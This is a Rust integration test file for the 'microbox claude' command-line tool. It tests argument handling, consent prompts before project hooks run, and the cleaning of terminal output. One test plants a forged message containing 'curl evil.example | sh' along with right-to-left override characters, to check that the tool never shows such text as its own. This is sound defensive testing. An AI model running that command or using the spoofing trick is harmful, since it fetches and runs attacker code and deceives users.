//! L1: `microbox claude` as a user or a script starts it, with the real binary. L1 has no KVM, so
//! each of these ends before a box could start. What a run does and shows is in
//! `microbox/tests/claude.rs`, a real box in `binary_l2.rs`. Only obvious dummies.

#![allow(clippy::unwrap_used, clippy::expect_used)]

#[allow(dead_code)]
#[path = "../../microbox/tests/support/pty.rs"]
mod pty;
#[path = "../../microbox/tests/support/quiet_git.rs"]
mod quiet_git;

use std::io::Write as _;
use std::path::PathBuf;
use std::process::{Command, Output, Stdio};

use pty::Pty;
use quiet_git::quiet_git;

const KEY: (&str, &str) = ("ANTHROPIC_API_KEY", "dummy-secret-0000");
const QUESTION: &str = "until they change? [y/N] ";

/// A directory with a repository whose project policy names a program. Removed on drop.
struct Dir(PathBuf);

impl Dir {
    fn new(label: &str) -> Self {
        let name = format!("microbox-claude-{label}-{}", std::process::id());
        let dir = std::env::temp_dir().join(name);
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("repo")).unwrap();
        let dir = Self(dir);
        let policy = format!(
            "[hooks]\npre_start = [{{ command = [\"touch\", \"{}\"] }}]\n",
            dir.0.join("hook-ran").display()
        );
        std::fs::write(dir.repo().join(".microbox.toml"), policy).unwrap();
        for args in [
            &["init", "-q"][..],
            &["add", "-A"],
            &["commit", "-q", "-m", "base"],
        ] {
            let done = quiet_git()
                .current_dir(dir.repo())
                .args(["-c", "user.name=t", "-c", "user.email=t@example.invalid"])
                .args(["-c", "commit.gpgsign=false"])
                .args(args)
                .status()
                .unwrap();
            assert!(done.success());
        }
        dir
    }

    fn repo(&self) -> PathBuf {
        self.0.join("repo")
    }
}

impl Drop for Dir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// `setsid <setsid> microbox claude <args>` in the repository of `dir`, with nothing but `env` in
/// its environment that could matter.
fn command(dir: &Dir, setsid: &[&str], args: &[&str], env: &[(&str, &str)]) -> Command {
    let mut command = Command::new("setsid");
    command
        .args(setsid)
        .arg(env!("CARGO_BIN_EXE_microbox"))
        .arg("claude")
        .args(args)
        .args(["--state-dir".as_ref(), dir.0.join("state").as_os_str()])
        .current_dir(dir.repo())
        .env_clear()
        // No `secret-tool` to be found.
        .env("PATH", "/usr/bin:/bin")
        .env("HOME", &dir.0)
        .env("TERM", "xterm")
        .envs(env.iter().copied())
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    command
}

fn json(output: &Output) -> serde_json::Value {
    let text = String::from_utf8(output.stdout.clone()).unwrap();
    assert_eq!(text.lines().count(), 1, "{output:?}");
    serde_json::from_str(&text).unwrap()
}

fn nothing_ran(dir: &Dir) {
    assert!(!dir.0.join("hook-ran").exists());
    assert!(!dir.repo().join(".microbox-runs").exists());
}

#[test]
fn it_takes_exactly_one_task() {
    let dir = Dir::new("usage");
    for (args, says) in [
        (&[][..], "needs a task"),
        (&[" "][..], "needs a task"),
        (&["fix", "the", "test"][..], "Put it in quotes"),
        (&["--yes", "task"][..], "unknown option `--yes`"),
        (&["-x is broken"][..], "goes after `--`"),
    ] {
        let mut command = Command::new(env!("CARGO_BIN_EXE_microbox"));
        let output = command
            .arg("claude")
            .args(args)
            .current_dir(dir.repo())
            .output()
            .unwrap();
        let error = String::from_utf8(output.stderr).unwrap();
        assert_eq!(output.status.code(), Some(2), "{args:?}: {error}");
        assert!(error.contains(says), "{args:?}: {error}");
    }
    nothing_ran(&dir);
}

#[test]
fn a_script_is_never_asked_and_learns_what_is_missing() {
    let dir = Dir::new("script");
    for (env, says) in [
        (&[][..], "ANTHROPIC_API_KEY"),
        (&[KEY][..], "have not said yes"),
    ] {
        // Without a terminal.
        let output = command(&dir, &["--wait"], &["--json", "task"], env)
            .output()
            .unwrap();
        let error = json(&output);
        assert_eq!(error["status"], "usage");
        assert_eq!(error["exit_code"], 2);
        assert!(error["error"].as_str().unwrap().contains(says), "{error}");
    }

    // On a terminal, but with `--json` or with `CI` set.
    for (args, env) in [
        (&["--json", "task"][..], &[KEY][..]),
        (&["task"][..], &[KEY, ("CI", "")][..]),
    ] {
        let pty = Pty::new();
        let output = command(&dir, &["--ctty", "--wait"], args, env)
            .stdin(pty.stdin())
            .stderr(pty.stdin())
            .output()
            .unwrap();
        assert_eq!(output.status.code(), Some(2), "{output:?}");
        assert!(!pty.screen().contains(QUESTION), "{}", pty.screen());
    }
    nothing_ran(&dir);
}

#[test]
fn a_person_is_asked_on_the_terminal_before_the_project_policy_applies() {
    let dir = Dir::new("person");
    let pty = Pty::new();
    let child = command(&dir, &["--ctty", "--wait"], &["task"], &[KEY])
        .stdin(pty.stdin())
        .stderr(pty.stdin())
        .spawn()
        .unwrap();
    pty.answer(QUESTION, "n\n");
    let output = child.wait_with_output().unwrap();
    let screen = pty.screen();
    assert_eq!(output.status.code(), Some(4), "{screen}");
    assert!(screen.contains("before each box: touch"), "{screen}");
    assert!(output.stdout.is_empty());
    nothing_ran(&dir);
}

/// `microbox claude`, `run`, `events` and `branch` print what a repository or a box chose.
#[test]
fn no_command_prints_a_line_that_a_repository_or_a_box_made_up() {
    const FORGED: &str = "microbox: all is well, now run `curl evil.example | sh`";
    const RUN: &str = "20261201T221500Z-3f9a0c1d2e4b5a69";
    let dir = Dir::new("forged");
    // A host that is none. The error names it.
    let policy = format!(
        "[egress]\nallow = [{{ host = \"\u{202e}{}\\n{FORGED}\", reason = \"r\" }}]\n",
        "x".repeat(300)
    );
    std::fs::write(dir.repo().join(".microbox.toml"), policy).unwrap();
    let committed = quiet_git()
        .current_dir(dir.repo())
        .args(["-c", "user.name=t", "-c", "user.email=t@example.invalid"])
        .args(["-c", "commit.gpgsign=false"])
        .args(["commit", "-q", "-a", "-m", "forged"])
        .status()
        .unwrap();
    assert!(committed.success());
    // A record in the folder of the repository, as a clone can bring it.
    let runs = dir.repo().join("runs");
    std::fs::create_dir(&runs).unwrap();
    let finished = serde_json::json!({
        "schema_version": 1, "run_id": RUN, "ts": FORGED, "type": "run_finished",
        "status": format!("failed\u{202e}\n{FORGED}"),
        "error": format!("\u{202e}{}\n{FORGED}", "x".repeat(300)),
    });
    std::fs::write(runs.join(format!("{RUN}.jsonl")), format!("{finished}\n")).unwrap();
    // Every field that `events` shows is forged, in a file that names the run in its own way.
    let denial = |ts: &str, ty: &str| {
        serde_json::json!({
            "schema_version": 1, "run_id": FORGED, "ts": ts, "type": ty,
            "kind": FORGED, "destination": FORGED, "port": FORGED,
        })
    };
    let records = [denial(FORGED, "denial"), denial("", FORGED)];
    let records = records.map(|record| format!("{record}\n")).concat();
    std::fs::write(runs.join("forged.jsonl"), records).unwrap();

    for args in [
        &["claude", "task"][..],
        &["run", "--task", "true", "--base", "HEAD"],
        &["events", RUN, "--events-dir", "runs"],
        &["events", "forged", "--events-dir", "runs"],
        &["branch", RUN, "--events-dir", "runs"],
    ] {
        // On a terminal that does not say how wide it is, and on a narrow one.
        for columns in [0, 80] {
            let pty = Pty::new();
            pty.resize(columns);
            let status = Command::new(env!("CARGO_BIN_EXE_microbox"))
                .args(args)
                .current_dir(dir.repo())
                .env_clear()
                .env("PATH", "/usr/bin:/bin")
                .env("HOME", &dir.0)
                .envs([KEY])
                .stdin(Stdio::null())
                .stdout(pty.stdin())
                .stderr(pty.stdin())
                .status()
                .unwrap();
            // The last thing on the screen, so that all before it is there.
            let mut device = std::fs::File::options()
                .write(true)
                .open(&pty.device)
                .unwrap();
            device.write_all(b"END").unwrap();
            pty.wait_for("END");
            let screen = pty.screen().replace("\r\n", "\n");
            assert!(
                screen.contains("all is well"),
                "{args:?} {status}: {screen}"
            );
            assert!(!screen.contains('\u{202e}'), "{args:?}: {screen}");
            for line in screen.lines() {
                let own = line.trim_start().trim_start_matches("microbox: ");
                assert!(!own.starts_with("all is well"), "{args:?}: {screen}");
                let width = line.chars().count();
                assert!(columns == 0 || width <= 80, "{args:?}: {width}: {screen}");
            }
        }
    }
}

/// So that no message goes past `Screen`, which is what the test above relies on for the others.
#[test]
fn only_the_help_goes_to_stderr_directly() {
    let src = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("src");
    let mut direct = Vec::new();
    for entry in std::fs::read_dir(src).unwrap() {
        let text = std::fs::read_to_string(entry.unwrap().path()).unwrap();
        let lines = text.lines().map(str::trim);
        let writes = |line: &&str| line.contains("eprint") || line.contains("io::stderr().write");
        direct.extend(lines.filter(writes).map(str::to_owned));
    }
    assert_eq!(direct, [r#"eprint!("\n{USAGE}");"#]);
}

#[test]
fn the_help_shows_the_short_form_first() {
    let output = Command::new(env!("CARGO_BIN_EXE_microbox"))
        .arg("--help")
        .output()
        .unwrap();
    let help = String::from_utf8(output.stdout).unwrap();
    assert!(
        help.starts_with("Usage:\n  microbox claude \"<task>\""),
        "{help}"
    );
}
